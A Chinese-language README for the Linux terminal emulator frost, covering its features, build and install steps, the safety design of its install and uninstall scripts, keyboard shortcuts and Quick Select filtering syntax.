- 长命令完成桌面通知：OSC 133 计时超过阈值（默认 10 秒）且命令不在正被注视的 pane（窗口失焦或非活动 pane）时提醒
- 分屏 pane 标题栏显示所在目录的 git 分支与脏状态（后台探测并缓存，从不逐帧运行 git）
- 有界 PTY 输入/输出队列、稳定会话身份校验和繁忙进程关闭保护
- Shell Agent 提案始终逐条人工审批；只有绑定 pane 处于空闲且提示符输入为空时才可发送，
  命令完成结果按一次性执行代次精确关联，迟到或仅后缀相同的输出不会推进 Agent
- 失败命令块（OSC 133 报告非零退出码的已完成块）在右键菜单与命令面板中提供
  **Fix with Agent** / **Explain with Agent** / **Retry** 动作。Fix/Explain 把精确命令、
  有界捕获输出和已验证的 cwd 作为框架化不可信上下文，开启一个全新的 Agent 任务：绝不接续
  无关的历史会话快照，任务始终按稳定会话 id 绑定来源 pane（焦点切换不影响），也不会替换仍在
  运行的已批命令、待审提案或未结束的会话。Retry 走守护式语义重放：仅精确、未截断、单行的命令，
  且仅当块记录的 cwd 与独立观测到的本地 shell 进程 cwd（`/proc`）一致时才执行——SSH/tmux 类
  包装进程的本地 cwd 不代表其报告的工作目录，因此失败关闭；此外还要求主屏幕、提示符空闲、
  输入为空且开启 bracketed paste。被 16 KiB 上限截断的命令与 Background 块一律不进入
  Retry/Agent 路径
- 失败命令的评审式纠正卡片（`command_correction_enabled`，默认关闭）：引擎与 anvil/forge/ember
  共用 `jterm_core::command_correction`。本机可验证的证据（目标自身给出的拼写建议、APT 索引、
  可执行 PATH）优先且从不联网；严格 JSON 的 AI 兜底另需 `ai_share_command_context = true`，
  未授权时静默跳过。卡片内容全部经引擎脱敏，危险命令带 `⚠ destructive:` 标签，
  未验证或被编辑过的候选只回填提示符、仍需自己按回车。详见“失败命令的评审式纠正”
- PTY 启动采用 fork→exec 错误握手；无效目录、shell/exec 失败会显示可重试诊断而不是崩溃
- 配置与快捷键热重载采用 last-known-good；坏文件会显示路径/行列并暂停自动写回
- 字体探测与桌面通知只调用固定可信系统程序，独立进程组内并发有界读取 stdout/stderr，
  统一超时后终止并回收整组；工作目录或可写 `PATH` 项不能替换这些后台 helper

## 构建与运行

目前支持 Linux。项目使用 Rust stable 工具链（`rust-toolchain.toml` 会由 rustup 自动选择），并需要 Fontconfig、Wayland/X11 和 OpenGL/EGL 的开发库。Ubuntu/Debian 可安装：

```bash
sudo apt-get install pkg-config libfontconfig1-dev libwayland-dev \
  libx11-dev libx11-xcb-dev libxcb1-dev libxcb-render0-dev \
  libxcb-shape0-dev libxcb-xfixes0-dev libxcursor-dev libxi-dev \
  libxrandr-dev libxkbcommon-dev libegl1-mesa-dev libgl1-mesa-dev \
  fonts-noto-color-emoji ffmpeg
```

Cargo 从 `jterm_core` 的同一提交 `d509e59b7ce65097f976fb7180fffb2fb7045609` 加载引擎、协议和媒体库。下文的 Python 发送与验证命令假设已将该提交检出到 `../jterm_core`。

```bash
rustup toolchain install stable --profile minimal --component rustfmt --component clippy
cargo build --release --locked
./target/release/frost
```

## 安装（含桌面集成）

```bash
./scripts/install.sh              # 构建并安装二进制 + 启动器条目
./scripts/install.sh --binary /path/to/frost  # 安装已构建的二进制，跳过 Cargo
./scripts/install.sh --dry-run    # 只打印将要执行的命令，不改动文件
./scripts/install.sh --no-desktop # 安装二进制 + workflow，省略桌面集成
./scripts/uninstall.sh            # 一并移除；配置与历史保留
```

在精简的 Ubuntu 24.04 或 26.04 X11 环境中运行预编译版时，frost 启动时会动态加载
`libxkbcommon-x11-0`，还需要可用的图形驱动。以下 Mesa 软件渲染依赖已在两个版本上验证。

```bash
sudo apt-get install --no-install-recommends \
  libxkbcommon-x11-0 libegl1 libegl-mesa0 libgl1 libglx-mesa0 \
  libgl1-mesa-dri libvulkan1 mesa-vulkan-drivers
```

透明 X11 窗口的 Vulkan 路径已验证 Ubuntu 24.04 的 Mesa 25.2.8 和 Ubuntu 26.04 的 Mesa 26.0.8。
Mesa 23.2.1 的 Lavapipe 会向 32 位透明窗口提交 24 位 X11 `PutImage`，触发 `BadMatch` 并显示黑窗。
旧环境可使用发行版提供的已修驱动，或用 `WGPU_BACKEND=gl frost` 保留透明窗口并走已验证的 X11 OpenGL 路径。

在本机原生 X11 下，如果 WGPU 选中了 Mesa llvmpipe 的 OpenGL 软件渲染，Frost 会先检查窗口是否支持 Tiny-Skia。检查通过后，默认用 Tiny-Skia 绘制，减少视频播放时整窗重绘的开销。硬件 GPU、Wayland、XWayland 和显式指定的渲染后端沿用原选择。可用 `ICED_BACKEND=wgpu frost` 强制使用 WGPU 做对照。
[原生同步输出验证与旧驱动修复记录](https://github.com/beamiter/jterm_core/blob/master/docs/terminal-plan/execution-2026-12-01.md#frost-transparent-vulkan-presentation-on-x11)

安装脚本会把六个 workflow 示例一并复制到运行时数据目录。默认前缀会遵循
`XDG_DATA_HOME`，未设置时对应
`~/.local/share/frost/workflows/`；标准 `/usr`、`/usr/local` 前缀则由
`XDG_DATA_DIRS` 覆盖，因此移动预构建二进制或删除源码 checkout 后仍有同一套示例。显式指定
`PREFIX` 时安装到 `PREFIX/share/frost/workflows/`；自定义的非 XDG 前缀需把
`PREFIX/share` 加入 `XDG_DATA_DIRS`。`--no-desktop` 只省略启动器、AppStream 与图标，
不省略这些运行时资源。

`--binary` 适合发布压缩包、CI 产物和发行版打包：安装器不会调用 Rust 工具链，仍会用同一套
受测路径安装二进制、workflow、desktop 文件、AppStream 元数据和图标。输入必须是可读且非
符号链接的普通文件；此路径要求 Linux 已挂载 `/proc/self/fd` 并提供 GNU `stat`，描述符固定不可用时会
明确报错。这里的 Bash 实现并非原子的 no-follow open；只有在文件成功打开且路径名与描述符
完成同一 inode 的身份复核后，之后再替换路径名才不会改变经该描述符复制的 inode。目标二进制
权限统一设为 `0755`。每个目标同目录中的私有临时 inode 会先被打开，内容与 mode 只通过这个
描述符写入，再由 GNU `mv -T` 原子替换；因此跨文件系统输入不依赖 inode 复用，复制期间被换掉
的临时名称会撤销事务所有权，既不会发布也不会在退出清理中删除替代物。复制失败
或发布阶段前退出会清理整批未提交临时文件并保留旧版本。binary、workflow、desktop、元数据与
图标会全部 staging 成功后才开始 rename；资源先发布，二进制作为最后一个提交点，因此任何
复制/转换失败都不会留下半升级。发布前还会为每个既有目标创建不跟随符号链接的同目录回滚
快照：优先 hardlink 原 inode，因此 owner/group、mode、xattr、hardlink 关系及 dangling symlink
对象都能原样恢复；文件系统或安全策略拒绝 hardlink 时回退到不跟随链接的 `cp -a`。普通文件
会复制进已打开且身份已记录的 reservation inode，并在命令后复核源、描述符与逻辑名称，此时保证
内容与 mode，但不承诺保留原 owner/group 或 inode。symlink fallback 则要求复制后的 link text、
uid/gid 与 mode 全部等于原链接，再为复制出的 symlink inode 创建第二个同目录 hardlink pin；
同时会在目标 parent 下创建随机、`0700`、由独立目录 fd 固定的私有目录，并在其中保留第三个
hardlink anchor。原始 link text（包括尾随换行）与元数据会随事务保存在内存中，防止三个
名称均被移除后复用相同 inode number 的外来 symlink 冒充快照；任一语义不一致、私有目录身份/
权限变化或无法建立 pin/anchor 都会在首次 publish 前失败。rename 失败或可捕获的终止信号会
按逆序恢复已尝试目标。真实安装会在 staging 前打开并记录每个物理目标目录，之后的临时文件
创建、rollback backup、发布 rename、逆序恢复及成功后的 backup 清理都只使用这个目录 fd 下的
相对名称。即使逻辑 parent 在 `mktemp`、`cat`/`cp`、`chmod`、`ln`、`mv` 或 `rm` 内被换成
指向另一目录的 symlink，
操作也只落在原目录 inode；紧随其后的身份检查会中止并绑定回滚，既不会删除新 referent 中的
同名文件，也不会在已提交的旧 parent 留下 backup。reservation 名称只有在确认消失后才会
复用，hardlink backup 必须与原目标 inode 完全一致；命令即使返回非零，只要观察到的
`(device,inode,name)` 已精确完成预期转换就会收敛为成功。相反，同名替代物会保留并给出诊断，
不会被后续 cleanup 再次删除。各 rename 自身原子，但整批
rename 不是文件系统事务：`SIGKILL`、掉电、并发目标替换或回滚本身的 I/O 故障仍可能留下混合
版本；恢复失败时 backup 会保留并打印路径，不会被清理。除上述条件外还需要 GNU coreutils 的
`cat`/`chmod`/`cmp`/`cp`/`ln`/`mktemp`/`mv`/`readlink`。它可与
`--prefix`、`--bin-dir`、`--no-desktop` 和 `DESTDIR` 组合使用。
零字节预编译产物会在旧目标改变前被拒绝。desktop、AppStream、SVG 与 PNG 源文件都在
构建/写入前预检，公共资源也以明确权限写入目标同目录临时文件后原子 rename。非根
`DESTDIR` 会先折叠重复 `/` 和词法 `.` 段，再从 `/` 起检查完整既存组件链；任何
符号链接都会在首次写入或删除前失败；安装会先验证 binary、workflow 以及每个 desktop
资源分支，卸载也会先验证完整目标集合，较晚的坏路径不会造成前面文件已改的部分状态。
所有最终安装目标还会在首次 rollback backup 前整批检查：只接受不存在、普通文件或将被原子
替换的 symlink；目录、FIFO、socket 与 device 会直接拒绝，FIFO 不会被打开或读取。
安装成功后的 legacy launcher 删除、desktop 校验及 desktop/icon cache helper 会复用提交前
绑定的 applications/icon 目录 fd；use point 前身份变化会跳过可选动作，helper 内换 parent
也只会访问原 inode。helper 失败或竞态只产生非致命警告，不会反转已经完成的安装。
卸载文件目标采用对称的整批预检：最终 symlink 只删除链接本身；目录、FIFO、socket 与
device 会在首个 `rm` 前拒绝并保持整套安装不变。workflow cleanup 目标还必须是未被替换的
真实目录，且只用非递归 `rmdir` 尝试删除空目录；非空用户目录及其自定义文件不会被遍历。
真实卸载会先把每个既有目标原子 rename 到同目录私有 quarantine；全部 rename 完成才进入
不可逆的 purge 阶段。中途 rename 失败或可捕获终止会逆序恢复原 inode；恢复失败会保留并
报告 quarantine。commit 后的 purge 或空目录清理失败只警告：目标名已删除，所以仍如实报告
卸载成功，同时给出可复制的 `mv -fT` 恢复命令。`SIGKILL`、掉电及并发替换仍超出该保证。
reservation placeholder、rollback backup 与待 purge 项都会在使用点核对记录的 inode；若
使用点看到名称已被换成 symlink 或其他对象，脚本既不会 unlink/restore 它，也不会把替代物
误报成原文件的恢复副本。
为绑定 parent 本身，真实卸载还会保持每个目标目录的只读 fd，并通过 Linux
`/proc/self/fd` 完成 reservation、rename、rollback 与 purge；即使逻辑 parent 在外部命令
执行期间被换成 symlink，文件操作仍只落在原目录 inode，随后检查会失败/警告而不沿新 referent。
若 purge 同时失败，恢复提示中的源和目标也会解析到这个已绑定目录，而不使用被替换的逻辑 parent。
因此真实安装和卸载需要可用的 procfs；dry-run 不需要，也不会打开目录。
提交后的空 workflow 目录清理以及 desktop/icon cache refresh 同样在提交前绑定目录 inode。
身份在执行前变化会跳过可选操作；若变化发生在 helper 内部，helper 只拿到 `/proc/self/fd`
路径，随后给出非致命警告。清理/刷新失败不会反转已经完成的卸载，成功摘要仍保持真实。
安装和卸载的绑定目录都按 `device:inode` 去重，各设有 16 个 fd 的固定上限；安装期间每个普通
rollback backup 还会保留一个只读 fd（同样最多 16 个），直到 rollback/cleanup 完成才关闭，
所以 backup 名被删除后立刻复用同一 inode number 也不能伪装成原快照。publish 已把 staged inode
移到目标时，旧 source 名若被不同 inode 回填会立即撤销名称所有权，命令非零仍按精确目标状态
收敛，后续 rollback/cleanup 不会触碰该替代物。symlink backup 不能由 Bash 以 no-follow fd
直接固定，因此主 backup、第二个公开 pin 与随机 `0700` 私有目录中的 anchor 必须同时匹配记录
inode、link-text digest 及 uid/gid/mode；pin reservation 在移除名称时仍由打开的 placeholder fd
防止 inode-number ABA。成功 cleanup 按 main、pin、anchor 顺序处理，每次 unlink 都重新检查逻辑
parent、私有目录 fd/身份/权限及尚存 peer；前一步成功不授权下一步。目录或名称出现任何歧义时会
fail closed，保留精确恢复副本和所有替代物，并只用绑定物理路径生成单行 `%q` 恢复命令，不读取
或显示 link text/referent。私有目录缩小了意外并发窗口，但不宣称抵御能以同一 uid 主动枚举并
修改事务私有目录的恶意进程。成功、失败和命令完成后返回非零的 cleanup 都只删除仍可验证属于
本事务的名称。同一物理
applications/workflow parent 的多个消费者仍各自执行 use-point identity 检查，正常完成、早退
与异常退出最终都由统一清理关闭池中描述符。
其中 `DESTDIR` 祖先检查只描述预检时的状态，不承诺抵御之后的并发路径替换；正常主机
prefix 不套用祖先检查，但目标类型与 quarantine 状态机在两种模式下都生效。

默认装到 `~/.local`（可用 `--prefix` / `--bin-dir` 覆盖，打包场景用 `DESTDIR`）：

| 内容 | 位置 |
| --- | --- |
| 二进制 | `~/.local/bin/frost` |
| 启动器条目 | `~/.local/share/applications/io.github.beamiter.frost.desktop` |
| 图标 | `~/.local/share/icons/hicolor/{scalable,128x128,256x256}/apps/io.github.beamiter.frost.*` |
| AppStream 元数据 | `~/.local/share/metainfo/io.github.beamiter.frost.metainfo.xml` |

安装与卸载脚本都从同一组运行时路径推导目标：二进制默认为 `PREFIX/bin/frost`，
桌面文件和图标位于 `PREFIX/share`。再次运行安装脚本会更新同一目标。`--bin-dir`
只覆盖二进制目录；之后卸载时也应传入同一个 `--bin-dir`。`DESTDIR` 只在这些
运行时绝对路径前追加打包根目录，desktop 文件中的 `Exec=` 仍指向不含
`DESTDIR` 的运行时路径。
这些运行时绝对路径可包含空格、Unicode 和 `.` 段；空值、控制字符和词法 `..` 段会被拒绝。
只有 `DESTDIR` 的拼写会按上文做词法规范化。
若 binary 目录不在 `PATH`，安装结束会输出一行可直接加入 `~/.profile` 的
`export PATH=...:"$PATH"`；目录使用 Bash 可逆 quoting，空格、单引号、`$` 等字符不会
截断或注入命令。`command -v frost` 检出的旧副本路径也以同样方式显示。

旧版源码安装脚本曾错误地把无参数安装写到 `~/.cargo/bin/frost`。新脚本不会
自动删除那个可能由用户显式管理的文件；若升级后 `command -v frost` 仍指向旧
位置，可先核对它确实是旧副本，再执行
`rm -f -- "$HOME/.cargo/bin/frost"`。卸载脚本总会同时移除所选 prefix 下的桌面
集成，因此不应仅为清理旧二进制而运行它。

这套桌面集成才让 frost 出现在 GNOME/KDE 的应用列表里，可搜索、可点击启动、可固定到
dock。有三个细节决定它到底显不显示，安装脚本都已处理：

- `Exec=` / `TryExec=` 会被改写成二进制的绝对路径（`/usr` 这类系统 prefix 保留相对
  形式以便重定位）。桌面会话的 `PATH` 在登录时就固定了，若 `~/.local/bin` 不在其中，
  `TryExec=frost` 会失败并让条目**整个从应用列表消失**。自定义路径中的空格、`$` 和
  反斜杠会按 Desktop Entry 规范分别编码到 `Exec` / `TryExec`；规范禁止可执行路径含
  `=`。含 `%` 的绝对路径还会落入「引号内 field code 行为未定义」的兼容陷阱，因此这
  两种路径在启用桌面集成时都会被安装器明确拒绝。
- 安装与卸载后都会刷新 `update-desktop-database` 和 `gtk-update-icon-cache`；陈旧的
  图标缓存会盖住刚装进去的图标。helper 只接收预提交绑定的目录 fd 路径；`DESTDIR`
  打包时跳过，交给包管理器处理。
- 安装器会尝试删除更名前遗留的 `io.github.beamiter.jterm3.desktop`；这一步发生在新版本
  完整提交之后，只是迁移清理。`DESTDIR` 下会在删除点再次检查目录祖先；路径变化、权限等
  原因导致删除失败时会警告并继续刷新缓存、报告安装成功。
- `StartupWMClass` 为 `io.github.beamiter.frost`，与窗口真实的 `WM_CLASS` 一致。
  iced 把 `window::Settings` 里的 `platform_specific.application_id` 同时用作 X11
  `WM_CLASS` 与 Wayland app_id；不设置时两者都是空字符串，桌面环境无法把窗口关联到
  条目，dock 里只会出现一个没有图标、无法固定的窗口。

窗口本身也带图标：`data/io.github.beamiter.frost-128.png` 内嵌进二进制并在启动时交给
winit，因此即便直接 `cargo run`、或条目还没安装，`_NET_WM_ICON` 也是设好的——启动器条目
只能覆盖桌面环境能关联上的窗口。

可用 `desktop-file-validate <条目>` 与 `gtk-launch io.github.beamiter.frost` 自检。

也可以只手动安装二进制：

```bash
install -Dm755 target/release/frost "$HOME/.local/bin/frost"
```

默认字体会优先使用 SauceCodePro Nerd Font；未安装时 iced/Fontconfig 会回退到系统字体。可以在设置面板中选择任意已安装的等宽字体。

## 常用快捷键

| 操作 | 快捷键 |
| --- | --- |
| 新建标签 | `Ctrl+Shift+T` |
| 复制 / 粘贴 | `Ctrl+Shift+C` / `Ctrl+Shift+V` |
| 仅复制所选命令块的输出 | `Alt+复制快捷键`（默认 `Ctrl+Alt+Shift+C`；显式绑定优先；可见终端文本选区优先） |
| 查找屏幕与近期回滚 | `Ctrl+Shift+F`（查找框内 `Ctrl+W` 切换整词匹配） |
| 查找框内的下一个 / 上一个匹配 | `F3` / `Shift+F3`，也可用 `Enter` / `Shift+Enter`。自定义的标签或窗格导航快捷键优先 |
| 跳到上一个 / 下一个命中行 | 终端或文件预览的查找框内按 `Ctrl+↑` / `Ctrl+↓` |
| 跳到文件预览中的第一处 / 最后一处匹配 | 预览的查找框内按 `Ctrl+Home` / `Ctrl+End`，自定义快捷键优先 |
| 跳到首个 / 末个匹配 | 终端查找框内按 `Ctrl+Home` / `Ctrl+End` |
| 按编号跳到匹配项 | 终端或文件预览查找框内按 `Alt+G`，输入编号后按 `Enter`，按 `Esc` 取消 |
| 仅在选中行内查找 | 在文件预览查找框按 `Alt+S` 或勾选 **In selection** |
| 复制文件预览中的全部命中行 | 文件预览查找框内按 `Ctrl+Shift+Y` |
| 复制单页源文件的位置 | 在行号框或预览查找框内按 `Ctrl+Alt+Y`，复制路径和所选行列 |
| 复制多页文档的位置 | 聚焦预览后按 `Ctrl+Alt+Y`，再按 `Ctrl+J` 可粘贴坐标跳回 |
| 复制终端或文件预览中的匹配原文 | 查找框内按 `Ctrl+Y` 复制当前项，`Ctrl+Alt+Shift+Y` 复制所有匹配项 |
| 复制终端查找结果 | `Ctrl+Y` 复制匹配原文，`Ctrl+Shift+Y` 复制当前行，`Ctrl+Alt+Y` 复制全部命中行 |
| 召回持久化命令历史 | `Ctrl+Shift+H`（浮层内 `F1` 查看筛选示例、`Ctrl+T` 切换最近 24 小时、`Ctrl+D` 切换当前目录、`Ctrl+O` 循环全部/成功/失败、`Ctrl+U` 折叠重复命令、`Ctrl+R` 切换常用排序、`Ctrl+E` 切换正则，Enter 只回填） |
| 复制命令历史当前页为 JSON | 在历史面板内按 `Ctrl+Alt+Y` |
| 复制命令历史中的当前记录 | `Ctrl+Y` 复制完整命令，`Ctrl+Shift+Y` 复制执行时的完整目录路径 |
| 查找替换（选中文本） | `Ctrl+Alt+R`（替换结果进剪贴板或回填提示符，从不改写 scrollback） |
| 上/下一个命令提示符 | `Ctrl+Shift+↑` / `Ctrl+Shift+↓`（需 shell 发送 OSC 133 集成序列） |
| 复制上一条命令输出 | `Ctrl+Shift+G`（同样依赖 OSC 133） |
| 搜索命令块 | `Ctrl+Alt+F` 打开[命令块浏览器](#命令块浏览器)，`F1` 查看筛选示例，`Ctrl+O` 切换搜索范围，`Ctrl+I` / `Ctrl+R` / `Ctrl+W` 切换大小写敏感、正则和整词匹配 |
| 复制命令块浏览器中的全部结果 | 在命令块浏览器内按 `Ctrl+Alt+Y` |
| 复制命令块浏览器中的当前结果 | `Ctrl+Y` 复制完整命令或整条输出行，`Ctrl+Shift+Y` 仅复制首次匹配的原文 |
| 命令块浏览器中的上下文 | `F2` 展开或收起上下文，展开后按 `F3` 连同上下文复制当前结果 |
| 添加/移除块书签 | `Ctrl+Shift+B`（仅作用于当前选择；无选择时按键继续交给 PTY；前后书签导航为 `Ctrl+,` / `Ctrl+.`） |
| Agent 修复 / 解释失败命令块 | `Ctrl+Alt+X` / `Ctrl+Alt+E`（作用于选中的或最新的失败块，需 OSC 133） |
| 重试失败命令块 | `Ctrl+Alt+T`（cwd 一致时原样重放该块命令） |
| 折叠/展开所选块输出 | `Ctrl+Alt+Z`（只作用于当前选中块；无选区时提示而不误折叠） |
| 全选命令块 | `Ctrl+Shift+A` |
| 清空已完成命令块 | `Ctrl+Shift+K`（显示块数并要求确认；保留一次有界撤销快照；保留当前提示符或运行中命令） |
| 撤销最近一次清空 | 命令面板 **Undo Clear Blocks**（可配置 `block:undo_clear`；不恢复书签或选区） |
| 审阅所选命令 | `Ctrl+Shift+I`（先打开只读审阅；显式点击 Insert 才回填，不执行） |
| 滚动审阅或比较报告 | `↑` / `↓` 逐行滚动，`PageUp` / `PageDown` 翻页，`Home` / `End` 跳到开头或末尾，`Esc` 关闭 |
| 切换输出变化类型 | `Ctrl+F7` / `Ctrl+Shift+F7` 循环切换全部、新增、删除和替换 |
| 跳到下一处 / 上一处变化 | `F7` / `Shift+F7`（仅在比较报告内） |
| 复制当前变化 | `Ctrl+C`（仅在比较报告已定位变化后） |
| 复制当前变化的旧行 / 新行 | `Alt+1` / `Alt+2`（仅在比较报告已定位变化后，保留原始行尾） |
| 展开或折叠比较报告中的相同行 | `Ctrl+G`（仅在有可折叠内容时可用） |
| [Workflow 选择器](#workflow-模板) | `Ctrl+Shift+M` 打开，`F1` 查看标签与参数筛选，`PgUp/PgDn` 翻页，`Ctrl+Home/End` 跳到首条或末条。Enter 打开参数表单或回填命令，不自动执行 |
| AI Chats | `Ctrl+Shift+Alt+A`（跨重启保存会话；也可从命令面板打开） |
| 命令面板 | `Ctrl+Shift+P` |
| 复核跨查询勾选项 | 在 Quick Select 内按 `Ctrl+R` 查看所有勾选项，再按一次返回 |
| 复制文件位置 JSON 数组 | Quick Select 内按 `Ctrl+Alt+Shift+Enter` 或点击 **Locations** |
| 复制工作流命令 | 工作流面板内按 `F2`，带参数的模板先打开表单，确认后再次按 `F2` |
| 复制 POSIX Shell 路径参数 | Quick Select 内按 `Alt+A` 或 `Ctrl+Alt+Enter` |
| 复制去重后的文件名 | Quick Select 内按 `Alt+N` 或点击 **Names** |
| 快速提取与复制（Quick Select） | `Ctrl+Shift+Space` 打开，`Insert` 勾选，`Ctrl+Enter` 批量复制，`Ctrl+Shift+Enter` 只复制去重后的路径 |
| JWM 远程桌面 | 命令面板 **Remote Desktop**（可绑定 `remote:desktop`） |
| 快速切换标签或窗格 | `Ctrl+Shift+L`，输入 `#3.2` 直达窗格，或输入 `窗格：` 后按标题查找 |
| 返回最近使用的另一个标签 | `Ctrl+Alt+P`，命令面板中的 **Switch to Last Used Tab**，可重绑为 `session:recent`。同一标签内切换窗格、标签重排和拖动预览不会改变访问顺序。 |
| 标签 1–8 / 最后一个 | `Ctrl+1`…`Ctrl+8` / `Ctrl+9` |
| 左右 / 上下分屏 | `Ctrl+Shift+E` / `Ctrl+Shift+D`（拆分聚焦 pane；同向并入同级，异向嵌套子分屏，最多 12 个 pane） |
| 方向聚焦 Pane | `Ctrl+Alt+方向键`（按几何位置跨嵌套跳转，边缘不回绕） |
| 调整 Pane 大小 | `Ctrl+Alt+Shift+方向键`（双击分割线均分该节点） |
| Pane 缩放（临时全屏） | `Ctrl+Shift+Z` |
| 交换相邻 Pane | `Ctrl+Shift+X` |
| 关闭聚焦 Pane / 当前标签 | `Ctrl+Shift+W`（分屏时其余 pane 保持） |
| 文件/标签侧栏 | `Ctrl+\`（打开 Files 时侧栏获得键盘焦点；Esc 交还终端） |
| Shell Agent | `Ctrl+Alt+G` |
| 设置 | `Ctrl+Shift+O` |
| 主内容放大 / 缩小 / 恢复默认字号 | `Ctrl+=` / `Ctrl+-` / `Ctrl+0` |
| 窗口透明度增 / 减 | `Ctrl+Alt+=` / `Ctrl+Alt+-`（写回配置 `opacity`，设置面板也有滑块） |

按 `Ctrl+Shift+P` 打开命令面板，输入 `查找文本`、`跨块搜索`、`命令历史` 或 `快速提取`，
再按 `Enter` 执行排在首位的可用命令。分屏时输入 `左右分屏` 或 `上下分屏` 即可指定布局。
完整短语中可以夹入半角或全角空格，例如 `左右　分屏`。
也可以搜索 `查找替换`、`复制上次输出`、`下一个书签` 或 `键盘快捷键`。
在命令面板搜索 `切换窗格` 或 `Switch Pane` 可直接打开窗格列表。
输入 `复制命令块输出`、`下一个失败块`、`均分窗格` 或 `切换侧栏` 也能直达相应操作。
英文关键词可以调换顺序，例如 `json export` 和 `pane right focus`。面板优先匹配命令名，也会查找说明文字。
用 `打开Claude`、`新建 OpenCode` 或 `Kimi CLI打开` 查找相应的启动操作。打开或恢复 CLI 的操作不会因为最近用过就排到空查询的首位。
如果已知 `keybindings.toml` 中的命令 ID，可直接输入 `edit:quick_select`。
用 `pane:` 列出窗格命令，再加空格分隔的关键词缩小范围。例如 `pane: right focus` 会选中向右切换焦点的命令。
也可以用全角冒号和空格输入 `pane：　right　focus`。

也可按当前生效的快捷键反查命令面板中的操作。可将一个 `key:` 条件和多个 `-key:` 排除条件与命令名、中文别名或命令 ID 组合，用空格隔开。
`shortcut:` 和 `快捷键：` 也可用。修改并重载按键配置后，提示和查询都会更新。

- `key:ctrl+shift+f` 或 `快捷键：Ctrl＋Shift＋F` 精确匹配整个组合。
- `key:f` 查找主键为 F 的操作。`key:ctrl+shift pane:` 查找同时包含 Ctrl 和 Shift 的窗格快捷键，允许额外修饰键。
- `key:bound`（`快捷键：已绑定`）只看有快捷键的操作。`key:unbound`（`快捷键：未绑定`）也会列出仅能从面板调用的操作。
- `key:f -key:alt` 查找主键为 F 且不需要 Alt 的快捷键。在默认配置下，保留终端查找，排除跨块搜索。
- `pane: key:ctrl+alt -key:shift` 查找同时使用 Ctrl 和 Alt、无需 Shift 的窗格快捷键。也可写成 `pane: 快捷键：Ctrl＋Alt -快捷键：Shift`。

一项操作可以绑定多组按键。每组按键分别接受所有条件筛选，面板只显示合格的组合。
单独使用 `-key:alt` 也会保留未绑定的操作。要限定在有快捷键的操作内，输入 `key:bound -key:alt`。
条件未填完时（例如 `key:f -key:`），按 Enter 不会执行旧结果。

按 `Ctrl+Shift+Space` 打开 **Quick Select**，也可按 `Ctrl+Shift+P`，搜索 `Quick Select` 后按 `Enter`。
从当前窗格复制路径、链接、网络地址、哈希或 UUID 时，输入关键词或类型名（`path`、`url`、`address`、`hash`、`uuid`）
进行筛选。用 ↑/↓ 或 Page Up/Down 移动，`Enter` 复制选中项，`Alt+1` 至 `Alt+9` 直接复制
筛选后的前九项之一。`Esc` 取消。

要**跨查询勾选**，可按 `Insert` 或点击行首复选框切换一项的勾选状态。`Ctrl+M` 勾选当前全部匹配项，
如果已全部勾选则只取消当前匹配项。`Ctrl+U` 清空所有勾选。换一个筛选条件可继续勾选，
例如先选一条网址，再输入 `type:path` 勾选几条路径。看到 **4 marked · 1 hidden** 时，
批量复制文本和 JSON 时仍包含被当前条件隐藏的那一项。

勾选后按 `Ctrl+R` 或点击 **Review marks** 查看所有勾选项，包含当前筛选隐藏的条目。
原查询暂时保留。用 `Insert` 或点击复选框移除不需要的项，清空后列表保持为空，批量复制也会停用。
再次按 `Ctrl+R` 或点击 **Back to filter** 可恢复原查询和选中位置。直接编辑查询也会退出复核。
窄窗中两个按钮分别简写为 **Review** 和 **Back**。

`Ctrl+Enter` 按原始列表顺序复制勾选项，去重后每行一项。未勾选时复制全部匹配项。
**JSON**、**Locations**、**Paths**、**Names** 和 **Args** 使用同一范围。只要筛选条件有效，即使列表为空也能复制隐藏的勾选项。
`Enter`、`Alt+数字` 和点击行正文始终只复制对应的单项。刷新或关闭面板会清空勾选。
复制后，即使先松开修饰键，仍按住的数字、字母或回车也不会连发到终端。松开后再按即可正常输入。

空格分隔的关键词可按任意顺序输入。用 `type:` 精确限定类型，例如 `type:path src .rs`
只显示同时包含 `src` 和 `.rs` 的路径。文件行号链接（如 `lib.rs#L7-L9`）和
`sandbox:/mnt/data/…` 路径会按原文复制。
输入 `类型：路径，网址 src` 或 `type:path,url src` 可同时查找含 `src` 的路径和网址。
类型可写成路径、网址（链接）、地址、哈希或标识符（UUID）。用逗号或顿号分隔，不加空格。
在类型条件前加 `-` 可排除一组类型，例如 `-类型：地址、哈希`。多个条件须同时满足。
类型拼错或留空时会显示 `Invalid type`，此时单项和批量复制均不可用。

用 `re:` 或 `正则：` 对候选项原文做 Rust 正则匹配，区分大小写，跳过零长度匹配。用 `-re:` 排除匹配的项。

- `ext:rs re:^src/ -re:parser` 只看以 `src/` 开头且不含 `parser` 的 Rust 路径。
- `类型：路径 正则：“(?i)release notes”` 查找包含这个短语的路径，忽略大小写。将整个条件写成 `"re:foo"` 可搜索字面文本。
- 最多组合 4 个正则条件，须同时满足。每个表达式的编译和 DFA 缓存上限各为 512 KiB，所有表达式共享 1 MiB 扫描预算。输入无效或超限时暂停全部复制，包括隐藏的勾选项。可先用 `type:` 或 `ext:` 缩小范围。

用 `host:example.org` 精确筛选网址的主机名。用 `host:*.example.org -host:old.example.org` 只保留子域并排除旧站点，根域不会命中。
可同时筛选 IP 和端口，例如 `主机：192.0.2.8:8080、localhost:3000` 或 `host:[::1]:443`。省略端口时不限端口，写了端口时只匹配明确显示该端口的结果。
主机筛选忽略大小写，只检查网址的主机部分和已识别的网络地址，不会联网。可与 `dir:src`、`ext:rs` 等条件组合。

用 `scheme:https,wss` 或 `协议：https、wss` 按网址的最外层协议筛选。例如 `scheme:https host:*.example.org port:443` 只匹配明确写出 443 端口的 HTTPS 子域网址。
`-scheme:file` 会排除文件网址，保留普通路径和独立地址。写错协议名会暂停复制。

用 `port:3000,8000-8100 -端口：8080` 查找端口 3000 或 8000 至 8100 的地址和网址，并排除 8080。
可与 `host:localhost` 组合。只匹配原文中明确写出的端口，范围为 0 到 65535。`port:0` 不匹配省略端口的网址。
文件行号、网址路径和查询参数中的数字不参与端口匹配。无效范围会暂停复制。

用 `来源：屏幕`（`source:grid`）只看打开时显示的终端网格。用 `来源：历史`
（`source:history`）只看来自已完成命令输出的条目。相同内容优先保留屏幕上的一份。
例如 `source:history ext:rs 行号：8` 只显示历史输出中涉及第 8 行的 Rust 文件。
`-来源：历史` 可排除历史输出。来源为空或拼错时会暂停复制。

复制带空格的路径时，屏幕上的 `“./本月 报告.pdf”` 会保留为一个候选项。
搜索 `类型：路径 “本月 报告”` 要求文字连续出现，空格数量也须一致。
